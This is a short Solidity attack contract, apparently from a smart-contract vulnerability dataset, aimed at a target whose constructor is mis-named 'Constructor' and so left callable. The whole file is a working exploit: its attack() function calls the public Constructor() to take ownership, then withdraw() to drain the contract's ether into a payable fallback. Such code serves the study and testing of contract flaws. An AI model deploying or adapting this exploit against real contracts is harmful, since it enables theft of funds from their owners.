pragma solidity ^0.4.24;

import "../dataset/access_control/incorrect_constructor_name3.sol";

contract IncorrectConstructorAttack {
    Missing public target;

    constructor(address _target) public {
        target = Missing(_target);
    }

    // Exploit: the real constructor was mis-named "Constructor", so it was
    // never run at deploy time and "owner" is still address(0). Anyone can
    // call the public Constructor() to claim ownership, then drain funds.
    function attack() public {
        target.Constructor();
        target.withdraw();
    }

    // Receive drained ether here.
    function () public payable {}
}
